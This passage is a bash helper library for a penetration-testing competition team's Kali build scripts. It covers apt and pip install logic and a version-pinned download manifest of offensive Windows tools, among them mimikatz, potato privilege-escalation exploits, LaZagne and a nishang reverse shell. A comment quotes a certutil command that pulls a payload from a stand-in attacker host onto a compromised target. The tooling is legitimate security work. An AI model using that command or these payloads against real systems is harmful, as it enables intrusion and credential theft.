#!/bin/bash
# lib.sh - shared helpers for start.sh / all.sh / ad.sh.
#
# WHY THIS FILE EXISTS
# print_*, fin_msg, apt_install and pip_ensure used to be copy-pasted into every
# installer. The line count was never the problem - DRIFT was. A fix applied to
# apt_install in all.sh did not reach ad.sh, and nothing anywhere reported the
# divergence. Same class of bug as the duplicated redactor in command_logging.sh.
#
# NOT sourced by smol-all.sh, on purpose: that script runs on a freshly rebuilt
# box where the repo clone may be partial, so it must not depend on a sibling file.
# That is the one place where duplication buys something real.
#
# Usage:  source "$SCRIPT_DIR/lib.sh"

# Guard against double-sourcing (all.sh -> lib.sh, and a helper that re-sources).
[ -n "${_CPTC_LIB_LOADED:-}" ] && return 0
_CPTC_LIB_LOADED=1

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; BLUE='\033[0;34m'; NC='\033[0m'

print_status()  { echo -e "${BLUE}[*]${NC} $1"; }
print_success() { echo -e "${GREEN}[+]${NC} $1"; }
print_error()   { echo -e "${RED}[-]${NC} $1"; }
print_warning() { echo -e "${YELLOW}[!]${NC} $1"; }

fin_msg() {
    echo -e "\n${GREEN}#################################${NC}"
    echo -e "${GREEN}  $1 DONE${NC}"
    # OPT-IN phase timing: set TIME_PHASES=1 to print how long each section took
    # plus a running total. OFF by default on purpose - the normal run's output is
    # the artifact we hand the client, and it should not carry benchmark noise.
    # SECONDS is the shell builtin (seconds since this process started).
    if [ "${TIME_PHASES:-0}" = "1" ]; then
        local now=$SECONDS d=$(( SECONDS - ${_FIN_LAST:-0} ))
        printf "${GREEN}  [+%dm%02ds this phase | %dm%02ds total]${NC}\n" \
               $((d/60)) $((d%60)) $((now/60)) $((now%60))
        _FIN_LAST=$now
    fi
    echo -e "${GREEN}#################################${NC}\n"
}

# ---------------------------------------------------------------------------
# WHOSE HOME IS IT?  - sudo-safe resolution of the operator's home directory
# ---------------------------------------------------------------------------
# THE PROBLEM. Under `sudo bash all.sh`, $HOME is /root. Every ~/dropzone,
# ~/.zshrc, ~/.BurpSuite and ~/pins.lock in these scripts then lands in /root:
# the tools install somewhere the operator cannot reach without sudo, the shell
# hooks are written to root's rc files so NOTHING is logged for the actual user,
# and the verification pass afterwards looks in the real home and reports
# NOT FOUND for things that installed fine. That is the same shape as the old
# /home/kali bug in REHEARSAL.md, and start.sh could only warn about it.
#
# THE FIX. Derive the home from the SCRIPT'S OWN PATH. An operator clones this
# repo into their own home, so the path we are executing from names them -
# /home/abdallah/cptc/scripts/... means the home is /home/abdallah - and that
# holds no matter who sudo says we are. The path is checked against passwd so a
# repo in an odd location cannot invent a user.
#
# Order: script path -> $SUDO_USER -> $HOME. Resolved once into $USER_HOME.
# USE $USER_HOME, NOT $HOME OR ~, ANYWHERE A PATH LANDS IN THE OPERATOR'S HOME.
cptc_user_home() {
    local probe="${1:-${BASH_SOURCE[0]}}" dir u home
    dir=$(cd "$(dirname "$probe")" 2>/dev/null && pwd) || dir=""
    # 1. the path we are running from names its owner
    if [[ $dir =~ ^/home/([^/]+)(/|$) ]]; then
        u="${BASH_REMATCH[1]}"
        home=$(getent passwd "$u" 2>/dev/null | cut -d: -f6)
        if [ -n "$home" ] && [ -d "$home" ]; then printf '%s\n' "$home"; return 0; fi
        if [ -d "/home/$u" ]; then printf '%s\n' "/home/$u"; return 0; fi
    fi
    # 2. sudo records who invoked it
    if [ -n "${SUDO_USER:-}" ] && [ "${SUDO_USER}" != "root" ]; then
        home=$(getent passwd "$SUDO_USER" 2>/dev/null | cut -d: -f6)
        if [ -n "$home" ] && [ -d "$home" ]; then printf '%s\n' "$home"; return 0; fi
    fi
    # 3. nothing better to go on
    printf '%s\n' "$HOME"
}

USER_HOME="${USER_HOME:-$(cptc_user_home)}"
# Who owns that home - used to hand back anything we create while root.
CPTC_USER="$(stat -c %U "$USER_HOME" 2>/dev/null || id -un)"
export USER_HOME CPTC_USER

# Give files back to the operator when we created them as root. A no-op for a
# normal run. Without this, a sudo build leaves root-owned ~/dropzone and
# ~/pins.lock that the operator then cannot write to.
own_user() {
    [ "$(id -u)" -eq 0 ] || return 0
    [ -n "${CPTC_USER:-}" ] || return 0
    chown -R "$CPTC_USER:" "$@" 2>/dev/null
    return 0
}

if [ "$USER_HOME" != "${HOME:-}" ]; then
    print_warning "Running as $(id -un), but installing for '$CPTC_USER' -> $USER_HOME"
    print_warning "  (resolved from this script's path; \$HOME said ${HOME:-unset})"
fi

# ---------------------------------------------------------------------------
# Install helpers - idempotent, and one failure never sinks a batch.
# ---------------------------------------------------------------------------
APT_FAILED=()      # apt packages that failed; callers report this at the end
APT_STALE=()       # installed, but an available upgrade could not be fetched
APT_UNAVAILABLE=() # subset of APT_FAILED: no install candidate in the configured repos
UNPINNED=()        # artifacts fetched without a version pin (see PINS below)
HASH_MISMATCH=()   # artifacts whose sha256 did not match the manifest

# Install apt packages ONE AT A TIME so a single failure is logged and skipped
# instead of aborting the whole 'apt install a b c' transaction. Already-present
# packages are detected with dpkg and skipped without hitting the network.
# ---------------------------------------------------------------------------
# IPv6 WITHOUT A ROUTE  - detect, do not assume
# ---------------------------------------------------------------------------
# A box whose resolver returns AAAA records but which has no usable IPv6 route
# makes apt hang and then fail per-package; that is how `seclists` died on one
# teammate's machine. The obvious fix, Acquire::ForceIPv4=true unconditionally,
# is wrong: it would break a genuinely IPv6-only network, and we do not know what
# the competition VDI gives us. So test for a default IPv6 route and only force
# v4 when there is not one. The test VM HAS a v6 default route
# ("default via fe80::2 dev eth0 proto ra"), so it is left alone there.
if ip -6 route show default 2>/dev/null | grep -q .; then
    APT_IPV4=""
else
    APT_IPV4="-o Acquire::ForceIPv4=true"
fi

# ONE place that actually runs apt-get, so every caller gets the same options.
# Extra args (e.g. --only-upgrade) come first, package name last.
#
# 'sudo env DEBIAN_FRONTEND=...' is REQUIRED: sudo strips the exported
# DEBIAN_FRONTEND, so without this, debconf prompts (docker.io's "Remove all
# Docker data?", neo4j's preconfigure) appear and fail the non-interactive
# install.
# The two Dpkg::Options close the OTHER interactive path that DEBIAN_FRONTEND
# does not cover: when a package ships a changed config file, dpkg stops and
# asks keep/replace. --force-confdef plus --force-confold answers "keep what is
# there" without asking, which is the right answer on a box we are building, and
# means an install can never block waiting for someone who is not watching.
#
# Acquire::Retries=3 is here for measured reasons, not theory. Run 3 lost
# libreoffice-writer outright to one unreachable mirror -
#   E: Failed to fetch http://mirrors.netix.net/kali/pool/.../liborcus...
#      Unable to connect to mirrors.netix.net:http: [IP: 87.121.121.4 80]
# - and the verification then correctly reported "soffice NOT installed", so the
# report-to-PDF path was silently gone. apt does not retry a failed fetch by
# default; the same install succeeded by hand minutes later. Kali's mirror pool
# is community-run and individual mirrors flake regularly.
#
# DPkg::Lock::Timeout=600 is NOT cosmetic either. On the clean-VM run the first
# FIVE packages of all.sh's main list were silently lost:
#   E: Could not get lock /var/lib/dpkg/lock-frontend.
#      It is held by process 10042 (apt-get)
#   [!] apt-transport-https FAILED to install
#   [!] libssl-dev / mc / seclists / golang FAILED to install
# Something else held the lock for a few seconds and apt-get gave up instantly,
# so five packages just did not get installed - including golang, which every
# go_install below depends on. Without a timeout ANY concurrent apt loses the
# race: an unattended-upgrades run, a background apt-daily, or the second
# terminal this repo's own NEXT STEPS tells the operator to use for jVision
# while all.sh churns. With it, apt waits for the lock instead of failing.
_apt_get_install() {
    # --force-unsafe-io: dpkg fsync()s after every unpacked file for crash-safety
    # we do not need on a throwaway engagement VDI. On an install-heavy run (this
    # script unpacks tens of thousands of files - metasploit, libreoffice, azure-cli)
    # that is a large, free speedup, and it compounds with the batching in
    # apt_install below. The only thing it trades away is recoverability across a
    # power-cut mid-unpack, which on a rebuildable box is worth nothing.
    sudo env DEBIAN_FRONTEND=noninteractive apt-get install -y \
         -o Dpkg::Options::=--force-confdef \
         -o Dpkg::Options::=--force-confold \
         -o Dpkg::Options::=--force-unsafe-io \
         -o DPkg::Lock::Timeout=600 -o Acquire::Retries=3 \
         $APT_IPV4 "$@"
}

# RETRY ONCE BEFORE GIVING UP. apt's own Acquire::Retries covers connection
# failures and timeouts, but NOT a definitive HTTP 4xx - apt treats that as a
# hard error and stops. Three separate runs, three different mirrors:
#   run 3: E: Unable to connect to mirrors.netix.net   -> lost libreoffice-writer
#   run 6: E: Failed to fetch .../sharphound_2.14.0.deb 403 Forbidden
#          [IP: 104.17.253.239]                        -> lost bloodhound
#   run 7: E: Failed to fetch .../sharphound_2.14.0.deb 403 Forbidden
#          [IP: 88.218.137.65] (mirror1.sox.rs)        -> RECOVERED by this retry
# In run 7 the retry worked exactly as intended: the second attempt resolved to
# kali.download and fetched only the 2,514 kB that was missing. That is three of
# seven end-to-end runs losing a package to a transient mirror or CDN fault.
# Note the shape of the failure in every case - a connection timeout FIRST, then
# a 403 on apt's own internal retry. These mirrors 403 under load, so a second
# attempt seconds later usually lands somewhere else and succeeds.
_apt_retry_once() {
    local what=$1; shift
    print_warning "$what failed - retrying once in 5s (transient mirror/CDN faults are common)"
    sleep 5
    _apt_get_install "$@"
}

# NEWEST-WINS FOR DISTRO PACKAGES.
# This used to `dpkg -s` and skip, which meant every tool the Kali ISO already
# shipped stayed at the ISO's version forever - impacket, netexec, certipy,
# nuclei, the lot. A box built the week of the engagement was no newer than the
# image. Present-but-older now gets --only-upgrade; present-and-current is a fast
# no-op, so re-runs stay cheap.
#
# This is deliberately SCOPED to the ~100 packages we name. It is NOT
# `apt full-upgrade`: that was 1389 packages on the test box, and it is what
# dragged Python 3.13 -> 3.14 mid-build and broke both pwntools and icspacket.
# Two tiers, on purpose - distro packages track current, PINNED artifacts
# (fetch_pinned) stay at a reviewed version. Those are opposite goals and
# fetch_pinned must not be "helpfully" made to chase latest.
#
# BOTH branches retry. The upgrade branch used to not, and run 7 showed why that
# was wrong: `responder` drew mirror.ourhost.az, got the same timeout-then-403 as
# sharphound did eleven minutes later, and - because it was already installed -
# fell down the no-retry path and stayed at 3.2.2.0-0kali1 while sharphound, four
# lines away in this same function, was rescued. Same fault, same minute, same
# file; one was handled and one was not. An upgrade that silently does not happen
# is quieter than a failed install but it still means the box is not what the
# manifest says it is.
# BATCH FIRST, ISOLATE ON FAILURE. This used to run one apt-get per package - ~60
# serial transactions, each re-running the solver and re-firing dpkg triggers
# (man-db, mime, ...). Batching into TWO transactions (one install, one upgrade)
# pays the solver and trigger cost once instead of per package; on the test box
# that is the difference between re-building the man-db index sixty times and once.
#
# The per-package loop existed ONLY to attribute a failure to a specific package
# for APT_FAILED/APT_STALE. That diagnostic is preserved exactly: a batch failure
# falls back to the old one-by-one pass over just that batch, so the culprit is
# still named - we only pay the slow path when something is actually broken, which
# the retry notes show is a minority of runs. Net installed set is identical.
#
# apt-get install --only-upgrade on an already-current package is a success no-op,
# so a mixed upgrade batch does not fail just because most packages are current -
# it only fails on a fetch fault, which is exactly when the fallback earns its keep.
# DROP WHAT THE REPOS CANNOT SUPPLY BEFORE THE BATCH, NOT AFTER IT FAILS.
# One name with no install candidate - renamed upstream, dropped from rolling,
# a typo - fails the WHOLE batch transaction, and that sends every package in it
# down the slow one-by-one fallback below: the solver and dpkg triggers run per
# package again, on EVERY run, until someone edits the list. A missing name is a
# deterministic fault, so detect it up front and keep the batch fast.
#
# One `apt-cache policy` call covers the whole list (read-only, no lock, no
# root). A name counts as unavailable when it has no block or "Candidate: (none)".
# That second case is ALSO what a purely virtual package looks like, and apt-get
# will happily install one whose name has a single provider - so a flagged name is
# confirmed with a dry-run `apt-get -s install` before it is dropped. Only flagged
# names pay for that, which on a healthy list is none of them.
# Prints "ok <pkg>" or "na <pkg>" per name. It runs in a subshell (the caller
# reads it through process substitution), so it must NOT touch APT_FAILED itself -
# the caller's read loop, which runs in the main shell, does the bookkeeping.
_apt_filter_available() {
    local pkg cand
    declare -A _cand=()
    while read -r pkg cand; do
        [ -n "$pkg" ] && _cand[$pkg]=$cand
    done < <(apt-cache policy "$@" 2>/dev/null | awk '
        /^[^ \t].*:$/ { p = substr($0, 1, length($0) - 1); sub(/:[a-z0-9]+$/, "", p); next }
        /^[ \t]+Candidate:/ { print p, $2 }')
    for pkg in "$@"; do
        cand=${_cand[$pkg]:-}
        if [ -n "$cand" ] && [ "$cand" != "(none)" ]; then
            echo "ok $pkg"
        elif apt-get -s -qq install "$pkg" &>/dev/null; then
            echo "ok $pkg"   # virtual package with a provider - apt resolves it
        else
            echo "na $pkg"
        fi
    done
}

apt_install() {
    local pkg st present=() missing=() avail=()
    for pkg in "$@"; do
        if dpkg -s "$pkg" &>/dev/null; then present+=("$pkg"); else missing+=("$pkg"); fi
    done

    # Only names that are NOT installed need the availability check: a present
    # package goes down the --only-upgrade branch, where an absent candidate is a
    # success no-op anyway. The read loop runs in THIS shell, so the appends stick.
    if [ ${#missing[@]} -gt 0 ]; then
        while read -r st pkg; do
            if [ "$st" = ok ]; then
                avail+=("$pkg")
            else
                print_warning "$pkg has NO install candidate in the configured repos - skipped (renamed or dropped upstream?)"
                APT_FAILED+=("$pkg")
                APT_UNAVAILABLE+=("$pkg")
            fi
        done < <(_apt_filter_available "${missing[@]}")
        missing=("${avail[@]}")
    fi

    # --- fresh installs: one transaction, per-package fallback on failure -------
    if [ ${#missing[@]} -gt 0 ]; then
        if _apt_get_install "${missing[@]}"; then
            for pkg in "${missing[@]}"; do print_success "$pkg installed"; done
        elif _apt_retry_once "batch install (${#missing[@]} pkgs)" "${missing[@]}"; then
            for pkg in "${missing[@]}"; do print_success "$pkg installed (on retry)"; done
        else
            print_warning "batch install failed - retrying each package to isolate the culprit(s)"
            for pkg in "${missing[@]}"; do
                if _apt_get_install "$pkg"; then
                    print_success "$pkg installed"
                elif _apt_retry_once "$pkg" "$pkg"; then
                    print_success "$pkg installed (on retry)"
                else
                    print_warning "$pkg FAILED to install (after a retry)"
                    APT_FAILED+=("$pkg")
                fi
            done
        fi
    fi

    # --- upgrades of already-present packages: same shape -----------------------
    if [ ${#present[@]} -gt 0 ]; then
        if _apt_get_install --only-upgrade "${present[@]}"; then
            for pkg in "${present[@]}"; do print_success "$pkg present (upgraded if newer was available)"; done
        elif _apt_retry_once "batch upgrade (${#present[@]} pkgs)" --only-upgrade "${present[@]}"; then
            for pkg in "${present[@]}"; do print_success "$pkg present (upgraded on retry)"; done
        else
            print_warning "batch upgrade failed - retrying each package to isolate the culprit(s)"
            for pkg in "${present[@]}"; do
                if _apt_get_install --only-upgrade "$pkg"; then
                    print_success "$pkg present (upgraded if newer was available)"
                elif _apt_retry_once "$pkg upgrade" --only-upgrade "$pkg"; then
                    print_success "$pkg present (upgraded on retry)"
                else
                    print_warning "$pkg present but upgrade failed after a retry (keeping what is there)"
                    APT_STALE+=("$pkg")
                fi
            done
        fi
    fi
}

# Idempotent pip install: skip entirely if the module already imports, so re-runs
# and cross-script duplicates don't re-resolve. $1=import name, rest=pip specs.
pip_ensure() {
    local mod=$1; shift
    if python3 -c "import $mod" &>/dev/null; then
        print_success "python: $mod already present (skip)"
        return
    fi
    # Invoke pip as a MODULE (python3 -m pip), never the bare `pip` wrapper, and
    # pin pip to the version already installed for the duration of the install.
    # WHY BOTH: some of these packages declare pip ITSELF as a runtime dependency
    # (pacu -> chalice is the one that bit us). A plain `pip install` then upgrades
    # pip into ~/.local, where it SHADOWS the distro pip and breaks the `pip`
    # console-script with "ImportError: cannot import name 'cli'". From that line
    # on every bare-`pip` call in the run dies - which is how principalmapper,
    # roadrecon and jwt_tool's deps all failed off a single pacu install.
    #   * `python3 -m pip` runs pip's own module entry point, so it works even if
    #     the `pip` wrapper is already broken - it cannot be shadowed the same way.
    #   * the pip==<installed> constraint satisfies chalice's "pip" dependency with
    #     the pip that is already here, so nothing is upgraded and nothing lands in
    #     ~/.local to shadow the distro copy. The break is prevented, not just
    #     survived. If a package genuinely needs a newer pip the resolver now fails
    #     LOUDLY here instead of silently corrupting pip for everything after it.
    local pv cons; cons=""
    pv=$(python3 -m pip --version 2>/dev/null | awk '{print $2}')
    local args=(install "$@" --break-system-packages)
    if [ -n "$pv" ]; then
        cons=$(mktemp)
        printf 'pip==%s\n' "$pv" > "$cons"
        args+=(-c "$cons")
    fi
    if python3 -m pip "${args[@]}"; then
        print_success "python: $mod installed"
    else
        print_warning "python: $mod FAILED to install"
    fi
    [ -n "$cons" ] && rm -f "$cons"
}

# ---------------------------------------------------------------------------
# PIN MANIFEST
# ---------------------------------------------------------------------------
# Every third-party artifact we download, in one place, with the version we
# intend and the sha256 we expect.
#
# EVERY URL HERE MUST BE IMMUTABLE. No `releases/latest/download`, no
# `/master/`, no `/main/`, no `refs/heads/`. A floating URL paired with a fixed
# sha256 is not a pin, it is a scheduled false alarm: run 4 reported
#     [-] linpeas SHA256 MISMATCH - expected 795e315c... got 7454e8f3...
#     [-]   Do NOT use this file until you know why.
# on a perfectly good file, because PEASS-ng had cut a release THREE HOURS
# earlier (20261003-ea9b2e92 -> 20261005-c6b483d8) and `latest` had moved under
# us. They ship every couple of days. The same shape was latent on nine more
# entries, eight of them raw `master` files.
#
# This matters beyond tidiness: a build that cries "possible supply-chain
# compromise" on a routine upstream release teaches the team to ignore the one
# time it is real. All ten were converted to a release tag or a full commit sha,
# and all eight raw files were re-fetched from their immutable URL and hashed:
# every one MATCHED the hash already in this file, so the content never changed -
# the references were simply aimed at a moving target.
#
# Bumping is a deliberate, reviewed act: change the URL and the sha together,
# then `bash pins.sh --verify <name>`. Do NOT make fetch_pinned chase latest -
# "always newest" and a pin manifest are opposite goals (distro packages are the
# tier that tracks current; see apt_install).
#
# THE PROBLEM THIS SOLVES: half of these used to be pinned (winpeas, pspy,
# chisel, kerbrute, windapsearch) and half tracked 'latest' / 'master' / '@latest'.
# That means two operators building on the same morning can end up with different
# binaries, "it worked on my box" stops being meaningful, and an upstream release
# can land in the middle of an engagement without anyone choosing it. The repo
# freeze the week before the event gives us SCRIPT stability, not ARTIFACT
# stability - this manifest is what gives us the second one.
#
# PIN_SHA values of "TBD" mean UNVERIFIED. They are not a placeholder to be
# guessed at: a wrong hash is worse than none. Fill them in during a rehearsal on
# a trusted network with:   bash pins.sh --record
# then commit the result. Until then every unpinned/unverified artifact is
# reported at the end of the run rather than silently accepted.
declare -A PIN_URL PIN_SHA PIN_VER

# --- pinned by version already ---
PIN_URL[winpeas]="https://github.com/peass-ng/PEASS-ng/releases/download/20261005-c6b483d8/winPEASx64.exe"
# 2024-10-11 -> 2026-10-03, which is upstream's latest release. sha re-computed.
PIN_VER[winpeas]="20261005-c6b483d8"; PIN_SHA[winpeas]="41b6546a00c2a94b929380032f9fb7788a2a920fa7cc45473634a818dd1557a1"

PIN_URL[pspy64]="https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64"
PIN_VER[pspy64]="v1.2.1";             PIN_SHA[pspy64]="c93f29a5cc1347bdb90e14a12424e6469c8cfea9a20b800bc249755f0043a3bb"

PIN_URL[chisel]="https://github.com/jpillora/chisel/releases/download/v1.12.0/chisel_1.12.0_linux_amd64.gz"
# v1.10.1 -> v1.12.0. v1.12.0 is upstream's current release (2026-08-29) and its
# own notes call it "a reliability and security release ... hardening
# unauthenticated surfaces"; v1.11.5's notes mention the ACL work. NOTE: a review
# recommended v1.11.8 specifically, on the grounds that "v1.12.x ships no linux
# binary, the URL 404s" - that is not so. v1.12.0 publishes 72 linux assets and
# chisel_1.12.0_linux_amd64.gz returns HTTP 206 at 4,724,737 bytes (checked
# 2026-10-05), so there is no reason to sit a release behind the hardening one.
PIN_VER[chisel]="v1.12.0";            PIN_SHA[chisel]="f3f180f1d93aa72cce4e6386f98cc06569a0146fbd65eb4423cf83e6434bcfe6"

PIN_URL[kerbrute]="https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64"
PIN_VER[kerbrute]="v1.0.3";           PIN_SHA[kerbrute]="710a9d2653c8bd3689e451778dab9daec0de4c4c75f900788ccf23ef254b122a"

PIN_URL[windapsearch]="https://github.com/ropnop/go-windapsearch/releases/download/v0.3.0/windapsearch-linux-amd64"
PIN_VER[windapsearch]="v0.3.0";       PIN_SHA[windapsearch]="15abbc5e2422158d64b4f604424972309fb79bb53b59bf5a527b16662d8636c1"

# --- NOT pinned: these track a moving target. Pin them at the next rehearsal. ---
# org is peass-ng, not carlospolop. The old name still 302s today (both return
# 206), so this was not broken - but it is a redirect we do not control, and
# line 178 above already used peass-ng, so the two were inconsistent.
PIN_URL[linpeas]="https://github.com/peass-ng/PEASS-ng/releases/download/20261005-c6b483d8/linpeas.sh"
PIN_VER[linpeas]="20261005-c6b483d8"; PIN_SHA[linpeas]="7454e8f3fc817fdb7de0818ac7b80a05071ebf4194f7a6e13689985033593870"

# powerup REMOVED 2026-10-05: PowerSploit archived 2021, no maintained fork, only
# ever pinnable to an untagged master. winPEAS + PrivescCheck cover the same
# ground and are pinned to real releases. powerview_ps1 from the same repo stays -
# it has no replacement.

PIN_URL[privesc_ps1]="https://raw.githubusercontent.com/enjoiz/Privesc/4e12265d23d11c96b73c66de13d678fc3b1be67d/privesc.ps1"
PIN_VER[privesc_ps1]="4e12265d (2023-03-06)";        PIN_SHA[privesc_ps1]="e61e343192305413e8275d0a9c75d76e0cf1d4beff1636846b6471718a6b94a6"

PIN_URL[privesccheck]="https://github.com/itm4n/PrivescCheck/releases/download/2026.09.30-1/PrivescCheck.ps1"
PIN_VER[privesccheck]="2026.09.30-1";       PIN_SHA[privesccheck]="60eacd57fc869e36170cc3cf1bdbc5da7aacfd799be353cd9509336b783e8389"

PIN_URL[username_anarchy]="https://raw.githubusercontent.com/urbanadventurer/username-anarchy/e0631915ee90afb7ffcabf7900043927ef2f8934/username-anarchy"
PIN_VER[username_anarchy]="e0631915 (2024-09-20)";   PIN_SHA[username_anarchy]="64832f9bcdb7a27d0928c7c52a8eda4a460f4e7065e607c96a3cbd09b8dafe36"

PIN_URL[upshell]="https://raw.githubusercontent.com/brightio/penelope/9f745d073e8b6e026f05d52c0f3e57dd9526d4f5/extras/manual_tty_upgrade.sh"
PIN_VER[upshell]="9f745d07 (2026-06-10)";              PIN_SHA[upshell]="a8ec5a7b2b79c20d1a53c55da0966c311acb67fd9be689583e49f29cc48fcc7b"

# --- added 2026-09-22 ------------------------------------------------------
# ysoserial: Java deserialisation gadget chains. Needs a JRE - openjdk-11-jdk is
# already in all.sh's apt list and all.sh verifies that 'java -version' runs.
PIN_URL[ysoserial]="https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar"
PIN_VER[ysoserial]="v0.0.6";          PIN_SHA[ysoserial]="2c9bddd6a1a4ec66c1078ea97dacb61eb66d1c41aec7b6d21e3c72214ce170f1"

# AzureHound: BloodHound's Entra ID / Azure collector. Ships as a ZIP, which is why
# 'unzip' joined all.sh's apt list.
PIN_URL[azurehound]="https://github.com/SpecterOps/AzureHound/releases/download/v3.1.1/AzureHound_v3.1.1_linux_amd64.zip"
PIN_VER[azurehound]="v3.1.1";         PIN_SHA[azurehound]="c049a766e9b70436ce4125c9aa5dc878709b34af9a7acf98c10acad95e955bf5"

# Android Studio: 1.5 GB download, ~4 GB installed. all.sh --ismael only.
# This is the ONE artifact in this manifest whose sha256 the vendor publishes on the
# download page, so it is pinned for real instead of TBD. If the pin trips, Google
# has shipped a new patch - update URL, version and hash together, never just the hash.
PIN_URL[android_studio]="https://edgedl.me.gvt1.com/android/studio/ide-zips/2026.1.4.8/android-studio-quail4-patch1-linux.tar.gz"
PIN_VER[android_studio]="2026.1.4.8"
PIN_SHA[android_studio]="25c97ca6c6b505f2a20bff962dfd28718327f61e25b09a9bc915f1dae7b1e534"

# --- added 2026-10-05: the Windows payload set --------------------------------
# These are NOT run on our Kali box and NOT run on our Windows box. They are
# payloads UPLOADED to compromised Windows targets, served off Kali - the flow the
# old team's notes/README.md documents verbatim:
#     kali$   cd ~/dropzone/windows && python3 -m http.server 9999
#     target> certutil -urlcache -split -f http://<kali>:9999/Rubeus.exe rb.exe
# That is why they live here and are fetched by ad.sh, rather than being installed
# by windows.ps1. They replace a 72 MB AD_Tools.zip that the previous team checked
# into the repo as an opaque blob: same tools, but versioned, hash-verifiable, and
# traceable to an upstream release instead of being 2024-vintage binaries of
# unknown provenance that we would have to explain if asked to (rules §4.3).
#
# Every URL below was confirmed to resolve on 2026-10-05.

PIN_URL[mimikatz]="https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20220919/mimikatz_trunk.zip"
PIN_VER[mimikatz]="2.2.0-20220919";  PIN_SHA[mimikatz]="7accd179e8a6b2fc907e7e8d087c52a7f48084852724b03d25bebcada1acbca5"

PIN_URL[printspoofer64]="https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe"
PIN_VER[printspoofer64]="v1.0";      PIN_SHA[printspoofer64]="8524fbc0d73e711e69d60c64f1f1b7bef35c986705880643dd4d5e17779e586d"

# GodPotato is the one that still works on Server 2016/2019/2022; JuicyPotato is
# kept because it is the one that works on the OLDER hosts an "aging" estate has.
PIN_URL[godpotato]="https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe"
PIN_VER[godpotato]="V1.20";          PIN_SHA[godpotato]="9a8e9d587b570d4074f1c8317b163aa8d0c566efd88f294d9d85bc7776352a28"

PIN_URL[juicypotato]="https://github.com/ohpe/juicy-potato/releases/download/v0.1/JuicyPotato.exe"
PIN_VER[juicypotato]="v0.1";         PIN_SHA[juicypotato]="0f56c703e9b7ddeb90646927bac05a5c6d95308c8e13b88e5d4f4b572423e036"

PIN_URL[semanagevolume]="https://github.com/CsEnox/SeManageVolumeExploit/releases/download/public/SeManageVolumeExploit.exe"
PIN_VER[semanagevolume]="public";    PIN_SHA[semanagevolume]="c1c4d399694bdb267baf11ebd65408541fc0521be0320b59d0785415a4a80572"

PIN_URL[lazagne]="https://github.com/AlessandroZ/LaZagne/releases/download/v2.4.7/LaZagne.exe"
PIN_VER[lazagne]="v2.4.7";           PIN_SHA[lazagne]="dc06d62ee95062e714f2566c95b8edaabfd387023b1bf98a09078b84007d5268"

PIN_URL[adpeas]="https://github.com/61106960/adPEAS/releases/download/v2.6.0/adPEAS.ps1"
PIN_VER[adpeas]="v2.6.0";            PIN_SHA[adpeas]="24e6bb7b35e2f5baba6202ae4184d215daf96b8b1be155fc0fabd7294fdbf474"

# --- raw master files: NOT pinnable, and that is upstream's fault, not ours ---
# PowerSploit is archived and was never tagged, so PowerView/PowerUp can only be
# taken from master. Same class as the linpeas/powerup entries above: they are
# fetched, recorded in pins.lock, and reported by pin_summary as unpinned.
PIN_URL[powerview_ps1]="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/f94a5d298a1b4c5dfb1f30a246d9c73d13b22888/Recon/PowerView.ps1"
PIN_VER[powerview_ps1]="f94a5d29 (2018-07-02)";     PIN_SHA[powerview_ps1]="507e8666c239397561c58609f7ea569c9c49ddbb900cd260e7e42b02d03cfd87"

# Powermad writes the machine account that the RBCD chain needs. The old team's
# notes/README.md RBCD walkthrough does not work without this file.
PIN_URL[powermad]="https://raw.githubusercontent.com/Kevin-Robertson/Powermad/ba445a34f5bcfad149a439071179a2bbecab9e7a/Powermad.ps1"
PIN_VER[powermad]="ba445a34 (2023-01-09)";          PIN_SHA[powermad]="3e0009375dafae4f4977c85be5f33ca3f1cd0903815053c0307cd32bd59abd49"

PIN_URL[invoke_runascs]="https://raw.githubusercontent.com/antonioCoco/RunasCs/2764a2fb4b59936c12bbbba51a9ec81c67fe2e7d/Invoke-RunasCs.ps1"
PIN_VER[invoke_runascs]="2764a2fb (2023-05-20)";    PIN_SHA[invoke_runascs]="69058ca0c4eada431047c0376db8a4728feffbacebbb9578e59f4c9113a342ca"

PIN_URL[sessiongopher]="https://raw.githubusercontent.com/Arvanaghi/SessionGopher/2d6f713be7ae0384a55ce7e0ea994ce3b87a651c/SessionGopher.ps1"
PIN_VER[sessiongopher]="2d6f713b (2017-05-08)";     PIN_SHA[sessiongopher]="ddbf3299675ffdd7e3475f8a4848f3ab6cdff8819348c75b9ac4d8fb76569a2c"

PIN_URL[invoke_psh_tcp]="https://raw.githubusercontent.com/samratashok/nishang/d745bdb20a81efe1ba3c447538d552c2b73b0f64/Shells/Invoke-PowerShellTcp.ps1"
PIN_VER[invoke_psh_tcp]="d745bdb2 (2017-12-18)";    PIN_SHA[invoke_psh_tcp]="0f1e223eaf8b6d71f65960f8b9e14c98ba62e585334a6349bcd02216f4415868"

# --- Microsoft live-download URLs: unversioned BY DESIGN at the vendor end ----
# download.sysinternals.com always serves "current": no version in the URL and no
# archive of older builds. A FIXED sha256 here therefore CANNOT be a pin - Microsoft
# rebuilds the zip in place (last seen 2026-11-05: PSTools.zip -> 740ac6fb..., now
# 5150080 bytes), and a hardcoded hash makes fetch_pinned fire a SHA256 MISMATCH on
# a perfectly genuine file - the single most alarming thing this script can say,
# and it blocks PsExec from being unpacked because fetch returns 1.
#
# So PIN_SHA is deliberately "TBD" for these two. TBD is not "we forgot" - it is the
# only honest state for an unversioned moving target. fetch_pinned/verify_on_disk
# treat TBD as UNPINNED (a warning, never a mismatch) and STILL call record_pin, so
# the hash that actually landed is written to pins.lock for the box-to-box diff -
# which is the only thing a recorded hash was ever wanted for here. Do NOT paste a
# hash back in: it will drift and alarm. (pins.sh --write skips moving targets for
# the same reason, so a rehearsal --write will not silently re-pin these.)
PIN_URL[pstools]="https://download.sysinternals.com/files/PSTools.zip"
PIN_VER[pstools]="current";          PIN_SHA[pstools]="TBD"

PIN_URL[accesschk]="https://download.sysinternals.com/files/AccessChk.zip"
PIN_VER[accesschk]="current";        PIN_SHA[accesschk]="TBD"

# --- the two SharpHounds. READ THIS BEFORE TOUCHING EITHER. ------------------
